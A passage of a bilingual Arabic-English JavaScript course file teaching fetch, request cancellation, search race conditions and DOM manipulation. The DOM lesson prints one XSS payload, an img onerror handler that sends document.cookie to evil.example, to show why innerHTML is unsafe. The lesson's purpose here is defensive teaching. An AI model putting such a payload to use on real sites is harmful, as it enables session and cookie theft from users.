          if (!res.ok) throw new Error('Order failed: ' + res.status);
          const order = await res.json();
        `, {
          title: t('POST بـ JSON', 'POST with JSON'),
          notes: [
            [4, 'لازم تحدد الـ `Content-Type` بنفسك مع JSON، وإلا السيرفر هيستقبله كـ `text/plain`.', 'You must set `Content-Type` yourself for JSON, or the server receives it as `text/plain`.'],
            [7, 'الـ `body` لازم يبقى string. لو بعت object مباشرة هيتبعت `"[object Object]"`.', '`body` must be a string. Passing an object sends `"[object Object]"`.'],
          ],
        }),
        code('javascript', `
          const form = document.querySelector('#avatar-form');
          form.addEventListener('submit', async (e) => {
            e.preventDefault();
            const data = new FormData(form);
            data.append('source', 'profile-page');

            const res = await fetch('/api/avatar', { method: 'POST', body: data });
            console.log(res.ok ? 'uploaded' : 'failed');
          });
        `, {
          title: t('رفع ملفات بـ FormData', 'Uploading files with FormData'),
          notes: [
            [4, '`FormData` بياخد كل الـ inputs بما فيها الـ `<input type="file">`.', '`FormData` collects every input, including `<input type="file">`.'],
            [7, '**ما تحددش** `Content-Type` هنا: الـ browser بيحطه `multipart/form-data` مع الـ boundary الصح.', '**Do not** set `Content-Type` here: the browser sets `multipart/form-data` with the correct boundary.'],
          ],
        }),
        h('أهم الـ options', 'Key options'),
        table(
          [t('الـ Option', 'Option'), t('القيم', 'Values'), t('ملاحظة', 'Note')],
          ['`method`', '`GET`, `POST`, `PUT`, `PATCH`, `DELETE`', t('الـ GET ما ينفعش يبقى ليه body', 'GET cannot have a body')],
          ['`credentials`', "`'same-origin'` (default), `'include'`, `'omit'`", t('`include` عشان تبعت cookies لـ origin تاني (والسيرفر لازم يسمح)', '`include` sends cookies cross-origin (the server must allow it)')],
          ['`cache`', "`'default'`, `'no-store'`, `'reload'`, `'no-cache'`", t('بيتحكم في الـ HTTP cache بتاع الـ browser', 'Controls the browser HTTP cache')],
          ['`signal`', 'AbortSignal', t('للإلغاء والـ timeout', 'For cancellation and timeouts')],
          ['`keepalive`', 'boolean', t('الطلب يكمل حتى لو الصفحة اتقفلت (analytics)', 'Lets the request outlive the page (analytics)')],
        ),
        tip(
          "عشان تبني query string بأمان استخدم `URLSearchParams`: `fetch('/api/search?' + new URLSearchParams({ q: 'كشري', page: 2 }))`. بيعمل encoding للحروف العربي والرموز لوحده.",
          "Build query strings safely with `URLSearchParams`: `fetch('/api/search?' + new URLSearchParams({ q: 'koshari', page: 2 }))`. It encodes non-ASCII characters and symbols for you.",
        ),
      ]),

      sec('abort', t('الـ AbortController: إلغاء الـ Requests', 'AbortController: cancelling requests'), [
        p(
          "الـ Promises نفسها ما بتتلغيش، بس العملية اللي وراها ممكن تتلغي لو الـ API بيدعم **`AbortSignal`**. الـ `AbortController` عنده حاجتين: `signal` بتديه للعملية، و `abort(reason?)` بتناديها لما عايز توقف. لما تعمل abort، الـ `fetch` بيقفل الـ connection والـ Promise بيعمل reject بـ `AbortError`.",
          "Promises themselves cannot be cancelled, but the operation behind them can if the API supports an **`AbortSignal`**. An `AbortController` has two parts: a `signal` you hand to the operation, and `abort(reason?)` you call to stop it. On abort, `fetch` closes the connection and its promise rejects with an `AbortError`.",
        ),
        code('javascript', `
          const controller = new AbortController();

          fetch('/api/report/big', { signal: controller.signal })
            .then((r) => r.json())
            .then((report) => console.log('report', report))
            .catch((err) => {
              if (err.name === 'AbortError') return console.log('cancelled by user');
              throw err;
            });

          document.querySelector('#cancel').onclick = () => controller.abort();
        `, {
          notes: [
            [3, 'نفس الـ signal ممكن يتدي لأكتر من request؛ `abort()` واحدة بتلغيهم كلهم.', 'The same signal can go to several requests; one `abort()` cancels them all.'],
            [7, 'الـ abort مش error حقيقي، فبنتجاهله ومش بنعرض رسالة خطأ.', 'An abort is not a real failure, so we ignore it rather than showing an error.'],
          ],
          output: 'cancelled by user',
        }),
        h('الـ Timeouts', 'Timeouts'),
        code('javascript', `
          try {
            const res = await fetch('/api/slow', { signal: AbortSignal.timeout(5000) });
            console.log(await res.json());
          } catch (err) {
            if (err.name === 'TimeoutError') console.log('server took too long');
            else if (err.name === 'AbortError') console.log('cancelled');
            else console.log('network error', err);
          }

          // Combine a user cancel with a timeout
          const userCancel = new AbortController();
          const signal = AbortSignal.any([userCancel.signal, AbortSignal.timeout(5000)]);
          fetch('/api/slow', { signal });
        `, {
          notes: [
            [2, '`AbortSignal.timeout(ms)` بيعمل signal بيتعمله abort لوحده بعد المدة، وبيلغي الطلب فعلًا (مش زي `Promise.race`).', '`AbortSignal.timeout(ms)` creates a signal that aborts itself after the delay and genuinely cancels the request (unlike `Promise.race`).'],
            [5, 'الـ timeout بيرمي `TimeoutError` مش `AbortError`، فتقدر تفرق بينهم.', 'A timeout throws `TimeoutError`, not `AbortError`, so you can tell them apart.'],
            [12, '`AbortSignal.any` بيدمج signals: أي واحد فيهم يعمل abort، الناتج يعمل abort.', '`AbortSignal.any` merges signals: if any aborts, the result aborts.'],
          ],
        }),
        version(
          "`AbortSignal.timeout` متاح في كل الـ browsers الحديثة من 2022. `AbortSignal.any` أحدث (Chrome 116+، Firefox 124+، Safari 17.4+).",
          "`AbortSignal.timeout` is available in every modern browser since 2022. `AbortSignal.any` is newer (Chrome 116+, Firefox 124+, Safari 17.4+).",
        ),
        info(
          "الـ `AbortSignal` مش لـ fetch بس: `addEventListener(type, fn, { signal })` بيشيل الـ listener لما تعمل abort، وكتير من APIs (streams، Node `fs/promises`) بيقبلوه. فكرته: \"زرار إلغاء موحد\".",
          "`AbortSignal` is not only for fetch: `addEventListener(type, fn, { signal })` removes the listener on abort, and many APIs (streams, Node `fs/promises`) accept it. Think of it as a universal cancel button.",
        ),
      ]),

      sec('race-condition', t('الـ Race Condition في البحث', 'The search race condition'), [
        p(
          "المستخدم بيكتب \"ك\" ثم \"كش\" ثم \"كشري\". بيطلع 3 requests. لو رد \"ك\" (نتايج كتير وبطيء) وصل **بعد** رد \"كشري\"، الشاشة هتعرض نتايج \"ك\" والـ input مكتوب فيه \"كشري\". الحل: كل request جديد **يلغي اللي قبله**.",
          "A user types \"p\", then \"pi\", then \"pizza\". Three requests go out. If the response for \"p\" (many results, slow) arrives **after** the one for \"pizza\", the screen shows results for \"p\" while the input says \"pizza\". The fix: each new request **aborts the previous one**.",
        ),
        diagram(t(`
          sequenceDiagram
            participant U as المستخدم
            participant B as Browser
            participant S as Server
            U->>B: "يكتب ك"
            B->>S: "GET ?q=ك"
            U->>B: "يكتب كشري"
            B->>S: "GET ?q=كشري"
            S-->>B: "نتايج كشري"
            S-->>B: "نتايج ك: وصلت متأخر وغطت على الصح"
        `, `
          sequenceDiagram
            participant U as User
            participant B as Browser
            participant S as Server
            U->>B: "types p"
            B->>S: "GET ?q=p"
            U->>B: "types pizza"
            B->>S: "GET ?q=pizza"
            S-->>B: "results for pizza"
            S-->>B: "results for p: late, overwrites the correct ones"
        `)),
        code('javascript', `
          const input = document.querySelector('#search');
          const list = document.querySelector('#results');
          let current;

          input.addEventListener('input', async () => {
            current?.abort();
            current = new AbortController();
            const { signal } = current;

            try {
              const res = await fetch('/api/search?' + new URLSearchParams({ q: input.value }), { signal });
              if (!res.ok) throw new Error('HTTP ' + res.status);
              const items = await res.json();
              list.replaceChildren(...items.map((i) => Object.assign(document.createElement('li'), { textContent: i.name })));
            } catch (err) {
              if (err.name !== 'AbortError') list.textContent = 'Search failed';
            }
          });
        `, {
          notes: [
            [6, 'بنلغي الطلب القديم قبل ما نبدأ الجديد.', 'Abort the previous request before starting a new one.'],
            [14, 'بنستخدم `textContent` مش `innerHTML` عشان نتجنب XSS. تفاصيل في [[browser-dom]].', 'Use `textContent`, not `innerHTML`, to avoid XSS. Details in [[browser-dom]].'],
            [16, 'الـ AbortError متوقع، مش بنعرضه كخطأ.', 'AbortError is expected, so we do not show it as a failure.'],
          ],
        }),
        tip(
          "اجمع ده مع **debounce** (في [[browser-debounce-throttle]]) عشان ما تبعتش request مع كل حرف أصلًا، وبعدين الـ abort يحمي من الردود المتأخرة.",
          "Combine this with **debounce** (in [[browser-debounce-throttle]]) so you do not send a request on every keystroke, and let abort protect you from late responses.",
        ),
      ]),

      sec('api-client', t('API Client صغير و Progress', 'A small API client and progress'), [
        p(
          "في أي مشروع حقيقي ما تكررش `if (!res.ok)` في 50 مكان. اعمل wrapper واحد بيضيف الـ base URL والـ headers والـ token والـ timeout، وبيحول الأخطاء لـ class واحدة واضحة.",
          "In a real project do not repeat `if (!res.ok)` in 50 places. Write one wrapper that adds the base URL, headers, token and timeout, and converts failures into one clear error class.",
        ),
        code('javascript', `
          export class ApiError extends Error {
            constructor(status, body) {
              super(body?.message ?? \`HTTP \${status}\`);
              this.name = 'ApiError';
              this.status = status;
              this.body = body;
            }
          }

          export async function api(path, { method = 'GET', body, signal, timeout = 10000 } = {}) {
            const signals = [AbortSignal.timeout(timeout)];
            if (signal) signals.push(signal);

            const res = await fetch(\`/api\${path}\`, {
              method,
              headers: {
                Accept: 'application/json',
                ...(body !== undefined && { 'Content-Type': 'application/json' }),
              },
              body: body !== undefined ? JSON.stringify(body) : undefined,
              credentials: 'include',
              signal: AbortSignal.any(signals),
            });

            const isJson = res.headers.get('content-type')?.includes('application/json');
            const data = res.status === 204 ? null : isJson ? await res.json() : await res.text();
            if (!res.ok) throw new ApiError(res.status, data);
            return data;
          }

          // usage
          try {
            const order = await api('/orders', { method: 'POST', body: { productId: 42 } });
          } catch (e) {
            if (e instanceof ApiError && e.status === 401) location.assign('/login');
          }
        `, {
          notes: [
            [1, 'error class خاصة بتشيل الـ status والـ body عشان الـ UI يقرر يعمل إيه.', 'A dedicated error class carries status and body so the UI can decide what to do.'],
            [18, 'بنحط `Content-Type` بس لو فيه body.', 'Set `Content-Type` only when there is a body.'],
            [26, 'الـ 204 No Content مفيهوش body، فلو عملت `json()` هيرمي.', 'A 204 No Content has no body, so `json()` would throw.'],
          ],
        }),
        h('قراءة Progress للتحميل', 'Reading download progress'),
        code('javascript', `
          async function downloadWithProgress(url, onProgress) {
            const res = await fetch(url);
            if (!res.ok) throw new Error('HTTP ' + res.status);
            const total = Number(res.headers.get('content-length')) || 0;
            const reader = res.body.getReader();
            const chunks = [];
            let received = 0;

            while (true) {
              const { done, value } = await reader.read();
              if (done) break;
              chunks.push(value);
              received += value.length;
              if (total) onProgress(received / total);
            }
            return new Blob(chunks);
          }
        `, {
          notes: [
            [5, '`res.body` هو `ReadableStream`؛ بنقراه chunk ورا chunk بدل ما نستنى الملف كله.', '`res.body` is a `ReadableStream`; we read it chunk by chunk instead of waiting for the whole file.'],
            [4, 'الـ `content-length` ممكن يكون مش موجود (compression أو chunked)، فلازم نتعامل مع ده.', '`content-length` may be missing (compression or chunked encoding), so handle that case.'],
          ],
        }),
        info(
          "الـ `fetch` لسه ما بيدعمش **upload progress** بشكل مباشر في كل الـ browsers. لو محتاج progress bar للرفع، `XMLHttpRequest` و `xhr.upload.onprogress` لسه الحل العملي.",
          "`fetch` still has no portable **upload progress** support. For an upload progress bar, `XMLHttpRequest` with `xhr.upload.onprogress` remains the practical option.",
        ),
      ]),

      sec('mistakes-best', t('أخطاء شائعة وأفضل الممارسات', 'Common mistakes and best practices'), [
        mistake("إنك تنسى `res.ok` وتفتكر إن الـ `catch` هيمسك الـ 500.", "Forgetting `res.ok` and assuming `catch` will handle a 500."),
        mistake("إنك تحط `Content-Type: multipart/form-data` يدوي مع `FormData`. ده بيشيل الـ boundary والسيرفر مش هيعرف يقرا الملف.", "Setting `Content-Type: multipart/form-data` by hand with `FormData`. It drops the boundary and the server cannot parse the file."),
        mistake("إنك تعرض رسالة خطأ للمستخدم لما الطلب يتعمله abort عن قصد.", "Showing an error message when a request was intentionally aborted."),
        mistake("إنك تحط tokens حساسة في `localStorage` وتبعتها في كل request. ده بيعرضها لأي XSS. شوف [[browser-storage]].", "Keeping sensitive tokens in `localStorage` and attaching them to every request, which exposes them to any XSS. See [[browser-storage]]."),
        best("اعمل wrapper واحد للـ API فيه timeout افتراضي، و `ok` check، و error class، واستخدمه في كل حتة.", "Create one API wrapper with a default timeout, an `ok` check and an error class, and use it everywhere."),
        best("أي request مرتبط بـ component أو input لازم يتلغي لما الـ component يتشال أو الـ input يتغير.", "Any request tied to a component or input should be aborted when the component unmounts or the input changes."),
      ]),
    ],
    quiz: [
      {
        q: t('`fetch` رجع status 404. الـ Promise حالته إيه؟', '`fetch` received a 404. What is the promise state?'),
        options: [t('rejected بـ TypeError', 'Rejected with TypeError'), t('fulfilled و `res.ok === false`', 'Fulfilled with `res.ok === false`'), t('rejected بـ AbortError', 'Rejected with AbortError'), t('pending', 'Pending')],
        answer: 1,
        explanation: t('الـ fetch بيعمل reject على أخطاء الشبكة بس. أي HTTP response يعتبر نجاح.', 'fetch only rejects on network failures. Any HTTP response is a fulfillment.'),
        difficulty: 'beginner',
      },
      {
        q: t('ليه ما بنحددش `Content-Type` لما نبعت `FormData`؟', 'Why do we not set `Content-Type` when sending `FormData`?'),
        options: [t('عشان FormData ما بيدعمش headers', 'FormData does not support headers'), t('عشان الـ browser بيحطه بالـ boundary الصح', 'The browser sets it with the correct boundary'), t('عشان السيرفر بيخمنه', 'The server guesses it'), t('عشان ده بيعمل CORS error', 'It causes a CORS error')],
        answer: 1,
        explanation: t('الـ multipart محتاج boundary عشوائي الـ browser هو اللي بيولده.', 'Multipart requires a random boundary that the browser generates.'),
        difficulty: 'intermediate',
      },
      {
        q: t('إيه الفرق بين `AbortSignal.timeout(5000)` و `Promise.race` مع timer؟', 'How does `AbortSignal.timeout(5000)` differ from `Promise.race` with a timer?'),
        options: [t('مفيش فرق', 'No difference'), t('الـ AbortSignal بيلغي الـ request فعلًا', 'AbortSignal actually cancels the request'), t('الـ race أسرع', 'race is faster'), t('الـ AbortSignal بيشتغل في Node بس', 'AbortSignal only works in Node')],
        answer: 1,
        explanation: t('الـ race بيوقف الاستنى بس والـ request بيكمل.', 'race only stops waiting; the request continues.'),
        difficulty: 'intermediate',
      },
      {
        q: t('عملت `await res.text()` وبعدين `await res.json()`. إيه اللي يحصل؟', 'You call `await res.text()` and then `await res.json()`. What happens?'),
        options: [t('بيشتغل عادي', 'It works'), t('TypeError: body already used', 'TypeError: body already used'), t('بيرجع `null`', 'Returns `null`'), t('بيعمل request تاني', 'It sends a second request')],
        answer: 1,
        explanation: t('الـ body stream بيتقري مرة واحدة. استخدم `clone()`.', 'The body stream is single-use. Use `clone()`.'),
        difficulty: 'intermediate',
      },
    ],
    exercises: [
      {
        title: t('Autocomplete من غير race conditions', 'Race-free autocomplete'),
        difficulty: 'intermediate',
        requirements: [
          t('input بيبحث في `https://dummyjson.com/products/search?q=` (أو mock).', 'An input that searches `https://dummyjson.com/products/search?q=` (or a mock).'),
          t('كل حرف جديد يلغي الطلب القديم.', 'Each keystroke aborts the previous request.'),
          t('timeout 4 ثواني مع رسالة "السيرفر بطيء".', 'A 4 s timeout with a "server is slow" message.'),
          t('ما تعرضش error لما الإلغاء يكون مقصود.', 'Show no error for intentional aborts.'),
        ],
        hints: [t('`AbortSignal.any([controller.signal, AbortSignal.timeout(4000)])`', '`AbortSignal.any([controller.signal, AbortSignal.timeout(4000)])`')],
        solution: {
          lang: 'javascript',
          code: `
const input = document.querySelector('#q');
const out = document.querySelector('#out');
let controller;

input.addEventListener('input', async () => {
  controller?.abort();
  controller = new AbortController();
  const q = input.value.trim();
  if (!q) return out.replaceChildren();

  try {
    const res = await fetch(
      'https://dummyjson.com/products/search?' + new URLSearchParams({ q }),
      { signal: AbortSignal.any([controller.signal, AbortSignal.timeout(4000)]) },
    );
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const { products } = await res.json();
    out.replaceChildren(...products.map((p) => {
      const li = document.createElement('li');
      li.textContent = p.title;
      return li;
    }));
  } catch (err) {
    if (err.name === 'AbortError') return;
    out.textContent = err.name === 'TimeoutError' ? 'Server is slow, try again' : 'Search failed';
  }
});
`,
        },
        explanation: t(
          'الـ controller القديم بيتلغي مع كل حرف، فأي رد متأخر بيترمي. الـ `AbortSignal.any` بيدمج الإلغاء اليدوي مع الـ timeout، والـ `err.name` بيفرق بينهم.',
          'The previous controller is aborted on every keystroke, so late responses are discarded. `AbortSignal.any` merges manual cancellation with the timeout, and `err.name` distinguishes them.',
        ),
      },
    ],
    interview: [
      {
        q: t('ليه الكود ده بيقع بـ "Unexpected token <": `const data = await (await fetch(url)).json()`؟', 'Why does `const data = await (await fetch(url)).json()` crash with "Unexpected token <"?'),
        a: t(
          'السيرفر غالبًا رجع error (404/500) بصفحة HTML، و `fetch` ما بيعملش reject على HTTP errors، فالـ `json()` حاول يعمل parse لـ HTML. الحل: تتشيك على `res.ok` (ومعاه الـ content-type) قبل `json()`، وترمي error فيه الـ status.',
          'The server probably returned an error (404/500) as an HTML page, and `fetch` does not reject on HTTP errors, so `json()` tried to parse HTML. Check `res.ok` (and the content type) before calling `json()`, and throw an error that includes the status.',
        ),
        level: 'junior',
        kind: 'debugging',
      },
      {
        q: t('إزاي تلغي fetch request؟ وإيه اللي بيحصل في السيرفر؟', 'How do you cancel a fetch request, and what happens on the server?'),
        a: t(
          'بـ `AbortController`: بتدي `signal` للـ fetch وتنادي `abort()`. الـ browser بيقفل الـ connection والـ Promise بيعمل reject بـ `AbortError`. السيرفر ممكن يكون **بدأ أو خلص** العملية، فالإلغاء مش rollback. لعمليات زي الدفع لازم idempotency keys ومش تعتمد على الإلغاء.',
          'With an `AbortController`: pass its `signal` to fetch and call `abort()`. The browser closes the connection and the promise rejects with `AbortError`. The server may have **already started or finished** the work, so aborting is not a rollback. For operations like payments, use idempotency keys rather than relying on cancellation.',
        ),
        level: 'mid',
        kind: 'concept',
        followUps: [t('إزاي تعرف إن الـ client قفل في Node؟', 'How does a Node server detect that the client disconnected?')],
      },
      {
        q: t('إيه هي race condition في الـ autocomplete وإزاي تحلها؟', 'What is the autocomplete race condition and how do you solve it?'),
        a: t(
          'الردود ممكن ترجع بترتيب غير ترتيب الطلبات، فرد قديم يغطي على الجديد. الحلول: إلغاء الطلب القديم بـ `AbortController`، أو مقارنة request id وتجاهل أي رد مش آخر واحد، ومعاهم debounce يقلل عدد الطلبات.',
          'Responses can arrive in a different order than requests, so a stale response overwrites a fresh one. Solutions: abort the previous request with `AbortController`, or tag requests with an id and ignore any response that is not the latest, combined with debounce to reduce request volume.',
        ),
        level: 'mid',
        kind: 'scenario',
      },
    ],
    related: ['browser-promise-combinators', 'browser-async-await', 'browser-debounce-throttle', 'browser-storage', 'http', 'api-design'],
    realWorld: [
      t('Search و autocomplete بيلغوا الطلبات القديمة.', 'Search and autocomplete that abort stale requests.'),
      t('API client موحد في أي SPA بيضيف auth و timeouts و error mapping.', 'A shared API client in every SPA adding auth, timeouts and error mapping.'),
      t('تحميل ملفات كبيرة مع progress bar بالـ streams.', 'Downloading large files with a progress bar using streams.'),
    ],
  },

  // ───────────────────────────────────────────────────────────── DOM
  {
    id: 'browser-dom',
    title: t('الـ DOM: اختيار العناصر والتعديل عليها', 'The DOM: Selecting and Manipulating Elements'),
    summary: t(
      'الـ DOM يعني إيه، إزاي تختار العناصر وتتحرك في الـ tree، وإزاي تعدل المحتوى والـ attributes والـ classes وتضيف وتشيل عناصر بأمان وبكفاءة.',
      'What the DOM is, how to select elements and traverse the tree, and how to change content, attributes and classes and add or remove elements safely and efficiently.',
    ),
    difficulty: 'beginner',
    minutes: 22,
    group: t('الـ Browser APIs', 'Browser APIs'),
    prerequisites: ['js-basics-objects', 'html'],
    objectives: [
      t('تفهم الـ DOM كـ tree من الـ nodes وعلاقته بالـ HTML', 'Understand the DOM as a tree of nodes and how it relates to HTML'),
      t('تختار العناصر بـ `querySelector` و `closest` وتعرف الفرق بين الـ live والـ static collections', 'Select elements with `querySelector` and `closest`, and know live versus static collections'),
      t('تعدل المحتوى بأمان (`textContent` مقابل `innerHTML`) وتعرف خطر الـ XSS', 'Change content safely (`textContent` versus `innerHTML`) and understand the XSS risk'),
      t('تفرق بين الـ attributes والـ properties وتستخدم `classList` و `dataset`', 'Distinguish attributes from properties and use `classList` and `dataset`'),
      t('تنشئ وتضيف عناصر كتير بكفاءة بـ `DocumentFragment` و `<template>`', 'Create and insert many elements efficiently with `DocumentFragment` and `<template>`'),
    ],
    sections: [
      sec('what', t('يعني إيه DOM؟', 'What is the DOM?'), [
        p(
          "لما الـ browser يقرا الـ HTML (زي ما شفنا في [[web|موديول الويب]])، بيحوله لـ **Document Object Model**: شجرة من الـ objects في الذاكرة، كل tag بيبقى **element node**، وكل نص بيبقى **text node**. الـ JavaScript ما بيعدلش الـ HTML file؛ هو بيعدل الشجرة دي، والـ browser بيعيد رسم الشاشة حسبها. يعني الـ DOM هو الـ **API** اللي بيربط كودك بالصفحة.",
          "When the browser parses HTML (see the [[web|web module]]), it builds the **Document Object Model**: an in-memory tree of objects where each tag becomes an **element node** and each piece of text a **text node**. JavaScript never edits the HTML file; it edits this tree, and the browser repaints accordingly. The DOM is the **API** that connects your code to the page.",
        ),
        code('html', `
          <body>
            <h1 id="title">Menu</h1>
            <ul class="menu">
              <li data-price="45">Koshari</li>
              <li data-price="30">Ful</li>
            </ul>
          </body>
        `),
        diagram(`
          flowchart TD
            D["document"] --> HTML["html"]
            HTML --> HEAD["head"]
            HTML --> BODY["body"]
            BODY --> H1["h1#title"]
            H1 --> T1["#text: Menu"]
            BODY --> UL["ul.menu"]
            UL --> LI1["li data-price=45"]
            UL --> LI2["li data-price=30"]
            LI1 --> T2["#text: Koshari"]
            LI2 --> T3["#text: Ful"]
        `, t('كل tag بقى element node، والنص جواه text node ابن ليه.', 'Each tag is an element node, and its text is a child text node.')),
        ul(
          ["**`window`**: الـ global object في الـ browser (الـ tab نفسه): timers، `location`، `localStorage`...", "**`window`**: the browser's global object (the tab itself): timers, `location`, `localStorage`…"],
          ["**`document`**: جذر الشجرة، ومنه بتبدأ أي عملية بحث.", "**`document`**: the root of the tree, where every lookup starts."],
          ["**Node** مقابل **Element**: كل element هو node، بس مش كل node element (فيه text و comment nodes).", "**Node** versus **Element**: every element is a node, but not every node is an element (there are text and comment nodes)."],
        ),
        info(
          "الـ DOM مش هو الـ HTML source. لو الـ HTML فيه غلطة (tag مش مقفول) الـ parser بيصلحها، ولو الـ JS ضاف عناصر، الـ View Source مش هيوريها بس الـ Elements panel في DevTools هيوريها. الـ DevTools بيعرض الـ DOM الحالي.",
          "The DOM is not the HTML source. If the HTML has an error (an unclosed tag) the parser repairs it, and elements added by JS will not appear in View Source but will in DevTools' Elements panel. DevTools shows the live DOM.",
        ),
      ]),

      sec('selecting', t('اختيار العناصر', 'Selecting elements'), [
        code('javascript', `
          const title = document.getElementById('title');
          const firstItem = document.querySelector('.menu li');
          const items = document.querySelectorAll('.menu li');
          const cheap = document.querySelectorAll('li[data-price="30"]');

          console.log(title.textContent);
          console.log(items.length);
          items.forEach((li) => console.log(li.textContent));

          const menu = firstItem.closest('ul');
          console.log(menu.matches('.menu'));
        `, {
          notes: [
            [2, '`querySelector` بياخد أي CSS selector وبيرجع **أول** match أو `null`.', '`querySelector` accepts any CSS selector and returns the **first** match or `null`.'],
            [3, '`querySelectorAll` بيرجع `NodeList` **static**: snapshot مش بيتغير لو الـ DOM اتغير.', '`querySelectorAll` returns a **static** `NodeList`: a snapshot unaffected by later DOM changes.'],
            [9, '`closest` بيطلع لفوق في الشجرة (من العنصر نفسه) لحد أول ancestor بيطابق الـ selector. مهم جدًا في الـ event delegation.', '`closest` walks up the tree (starting with the element itself) to the first ancestor matching the selector. Essential for event delegation.'],
            [10, '`matches` بيقولك العنصر ده بيطابق selector ولا لأ.', '`matches` tells you whether the element matches a selector.'],
          ],
          output: 'Menu\n2\nKoshari\nFul\ntrue',
        }),
        table(
          [t('الـ Method', 'Method'), t('بيرجع', 'Returns'), t('Live؟', 'Live?')],
          ['`getElementById`', 'Element | null', '—'],
          ['`querySelector`', 'Element | null', '—'],
          ['`querySelectorAll`', 'NodeList', t('لأ (static)', 'No (static)')],
          ['`getElementsByClassName` / `getElementsByTagName`', 'HTMLCollection', t('أيوه (بيتحدث لوحده)', 'Yes (auto-updates)')],
          ['`el.children`', 'HTMLCollection', t('أيوه', 'Yes')],
          ['`el.childNodes`', 'NodeList', t('أيوه، وفيه text nodes', 'Yes, includes text nodes')],
        ),
        mistake(
          "إنك تلف على `getElementsByClassName('item')` وتشيل الـ class جوه الـ loop. الـ collection live فبيتقلص وإنت بتلف، وهتلاقي نص العناصر بس اتعدلت. استخدم `querySelectorAll` أو `Array.from`.",
          "Looping over `getElementsByClassName('item')` while removing that class. The collection is live and shrinks as you go, so only half the elements change. Use `querySelectorAll` or `Array.from`.",
        ),
        h('التنقل في الشجرة', 'Traversing the tree'),
        code('javascript', `
          const ul = document.querySelector('.menu');
          console.log(ul.children.length);
          console.log(ul.childNodes.length);
          console.log(ul.firstElementChild.textContent);
          console.log(ul.firstElementChild.nextElementSibling.textContent);
          console.log(ul.parentElement.tagName);
        `, {
          notes: [
            [3, '`childNodes` بيعد الـ whitespace text nodes اللي بين الـ tags كمان، فالرقم أكبر.', '`childNodes` also counts whitespace text nodes between tags, so the number is larger.'],
            [4, 'استخدم دايمًا نسخ الـ *Element* (`firstElementChild`، `nextElementSibling`) عشان تتجنب الـ text nodes.', 'Prefer the *Element* variants (`firstElementChild`, `nextElementSibling`) to skip text nodes.'],
          ],
          output: '2\n5\nKoshari\nFul\nBODY',
        }),
      ]),

      sec('content', t('تعديل المحتوى: textContent و innerHTML', 'Changing content: textContent and innerHTML'), [
        table(
          [t('الـ Property', 'Property'), t('بيعمل إيه', 'What it does'), t('أمان', 'Safety')],
          ['`textContent`', t('بيقرا/يكتب نص خام. الـ HTML بيتعرض كحروف.', 'Reads/writes raw text. HTML appears literally.'), t('آمن ✔', 'Safe')],
          ['`innerText`', t('زي textContent بس بيراعي الـ CSS (المخفي مش بيظهر) وبيعمل **layout** عشان يحسب.', 'Like textContent but CSS-aware (hidden text excluded) and triggers **layout** to compute.'), t('آمن بس أبطأ', 'Safe but slower')],
          ['`innerHTML`', t('بيعمل parse للـ string كـ HTML.', 'Parses the string as HTML.'), t('**خطر XSS** مع أي input من المستخدم', '**XSS risk** with any user input')],
        ),
        code('javascript', `
          const comment = '<img src=x onerror="fetch(\\'https://evil.example/?c=\\' + document.cookie)">';

          box.innerHTML = comment;
          box.textContent = comment;
        `, {
          title: t('ليه innerHTML خطر', 'Why innerHTML is dangerous'),
          notes: [
            [3, 'الـ browser بيعمل `<img>` حقيقية، الصورة بتفشل، والـ `onerror` بيتنفذ ويبعت الـ cookies لـ attacker. ده **XSS**.', 'The browser creates a real `<img>`, the image fails, and `onerror` runs and leaks cookies to an attacker. That is **XSS**.'],
            [4, 'هنا بيظهر كنص عادي ومفيش حاجة بتتنفذ.', 'Here it appears as plain text and nothing executes.'],
          ],
        }),
        warn(
          "قاعدة: أي data جاية من المستخدم أو من API تتعرض بـ `textContent` أو بـ `createElement`. لو **لازم** تعرض HTML (زي محتوى rich text)، اعمله sanitize بـ library زي DOMPurify. الـ frameworks (React، Angular) بيعملوا escape تلقائي، والـ \"escape hatches\" بتاعتهم (`dangerouslySetInnerHTML`، `[innerHTML]`) فيها نفس الخطر. الموضوع بالتفصيل في [[security]].",
          "Rule: any data from users or an API is rendered with `textContent` or `createElement`. If you **must** render HTML (rich text), sanitize it with a library such as DOMPurify. Frameworks (React, Angular) escape automatically, and their escape hatches (`dangerouslySetInnerHTML`, `[innerHTML]`) carry the same risk. See [[security]] for depth.",
        ),
      ]),

      sec('attributes-classes', t('الـ Attributes والـ Properties والـ Classes', 'Attributes, properties and classes'), [
        p(
          "الـ **attribute** هو اللي مكتوب في الـ HTML (`value=\"Mona\"`)، والـ **property** هي القيمة الحالية على الـ object في JS (`input.value`). في الأول بيبقوا زي بعض، بس لما المستخدم يكتب في الـ input الـ property بتتغير والـ attribute بيفضل زي ما هو (بيمثل القيمة الابتدائية).",
          "An **attribute** is what is written in HTML (`value=\"Mona\"`); a **property** is the current value on the JS object (`input.value`). They start out equal, but when the user types, the property changes while the attribute stays the same (it represents the initial value).",
        ),
        code('javascript', `
          const input = document.querySelector('input[name="user"]');
          input.value = 'Ahmed';
          console.log(input.value, input.getAttribute('value'));

          const li = document.querySelector('li');
          console.log(li.dataset.price, typeof li.dataset.price);
          li.dataset.inStock = 'true';

          li.classList.add('selected');
          li.classList.toggle('sold-out', Number(li.dataset.price) > 40);
          console.log(li.className);

          li.style.setProperty('--accent', '#e63946');
          li.hidden = true;
        `, {
          notes: [
            [3, 'الـ property اتغيرت؛ الـ attribute لسه القيمة اللي في الـ HTML.', 'The property changed; the attribute still holds the HTML value.'],
            [6, '`dataset` بيقرا `data-*` attributes. القيم دايمًا **strings**.', '`dataset` reads `data-*` attributes. Values are always **strings**.'],
            [7, '`inStock` بيتحول لـ `data-in-stock` في الـ HTML (camelCase ↔ kebab-case).', '`inStock` becomes `data-in-stock` in HTML (camelCase ↔ kebab-case).'],
            [10, 'الـ argument التاني بيخلي `toggle` يضيف لو `true` ويشيل لو `false`.', 'The second argument makes `toggle` add when `true` and remove when `false`.'],
            [13, 'أحسن من تعديل styles كتير: غير CSS variable أو class وسيب الـ CSS يشتغل.', 'Better than setting many inline styles: change a CSS variable or class and let CSS do the work.'],
          ],
          output: "Ahmed Mona\n45 string\nselected sold-out",
        }),
        best(
          "غير الشكل بـ classes مش بـ `el.style.x = …`. الـ CSS يفضل في ملفات الـ CSS، والـ JS بس بيقول \"الحالة اتغيرت\". ده أسهل في الـ maintenance وبيقلل الـ style recalculations.",
          "Change appearance with classes, not `el.style.x = …`. CSS stays in stylesheets; JS only says \"the state changed\". It is easier to maintain and reduces style recalculations.",
        ),
      ]),

